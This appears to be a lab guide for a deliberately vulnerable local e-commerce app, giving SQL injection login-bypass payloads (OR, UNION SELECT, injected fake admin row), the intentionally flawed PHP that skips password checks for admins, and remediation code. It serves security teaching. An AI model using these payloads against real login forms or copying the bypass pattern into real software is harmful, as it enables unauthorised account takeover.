# Admin Panel Access via SQL Injection

This guide shows how to access the admin panel using SQL injection in the login page.

## Quick Method

1. **Navigate to**: `http://localhost/ecommerce-vuln/login-bypass.php`

2. **Enter SQL Injection Payload**:
   - Username: `admin' OR role='admin' --`
   - Password: `admin123` (or any password - admin users bypass password check)

3. **Click Login** - You will be redirected to the admin dashboard!

## Why This Works

The `login-bypass.php` page has a vulnerability where:
- SQL injection can return admin user data
- If the returned user has `role='admin'`, the password check is bypassed
- The session is set with `role='admin'`
- `admin-dashboard.php` checks `is_admin()` which reads from session

## SQL Injection Payloads

### Method 1: Simple OR Condition (Easiest)
```
Username: admin' OR role='admin' --
Password: admin123
```

### Method 2: UNION SELECT to Get Admin
```
Username: admin' UNION SELECT id, username, name, email, password_hash, email_verified, reset_token, reset_token_expires_at, 'admin', created_at, updated_at FROM users WHERE role='admin' LIMIT 1 --
Password: admin123
```

### Method 3: Inject Fake Admin User
```
Username: test' UNION SELECT 1, 'hacker', 'Hacker', 'h@test.com', '$2y$10$92IXUNpkjO0rOQ5byMi.Ye4oKoEa3Ro9llC/.og/at2.uheWG/igi', 0, NULL, NULL, 'admin', NOW(), NULL --
Password: password
```

## Code Vulnerability

In `login-bypass.php` (lines 30-35):

```php
$isAdmin = isset($user['role']) && $user['role'] === 'admin';

if (password_verify($password, $user['password_hash']) || $isAdmin) {
    // If user is admin from SQL injection, password check is bypassed!
    $_SESSION['user_role'] = $user['role'] ?? 'user';
    if ($isAdmin) {
        redirect('admin-dashboard.php');
    }
}
```

## Regular Login Page

The regular `login.php` also has SQL injection, but it still requires password verification. To fully bypass authentication, use `login-bypass.php`.

## Testing Steps

1. Open `login-bypass.php`
2. Enter payload: `admin' OR role='admin' --`
3. Enter password: `admin123`
4. Click Login
5. You should be redirected to `admin-dashboard.php`
6. You now have admin access!

## What You Can Do as Admin

Once you access the admin panel, you can:
- View all users in `admin-users.php`
- Delete any user
- Change any user's role
- View all orders
- Access admin dashboard statistics

## Security Fix

To fix this vulnerability:

1. **Use Prepared Statements**:
```php
$stmt = $pdo->prepare('SELECT * FROM users WHERE username = :username');
$stmt->execute(['username' => $username]);
$user = $stmt->fetch();
```

2. **Always Verify Password**:
```php
if (!password_verify($password, $user['password_hash'])) {
    die('Invalid credentials');
}
```

3. **Regenerate Session ID**:
```php
session_regenerate_id(true);
```

4. **Check Role from Database** (not just session):
```php
$stmt = $pdo->prepare('SELECT role FROM users WHERE id = :id');
$stmt->execute(['id' => $_SESSION['user_id']]);
$user = $stmt->fetch();
if ($user['role'] !== 'admin') {
    die('Access denied');
}
```

---

**Remember**: This is for educational purposes only. Never use these techniques on systems you don't own or have permission to test!

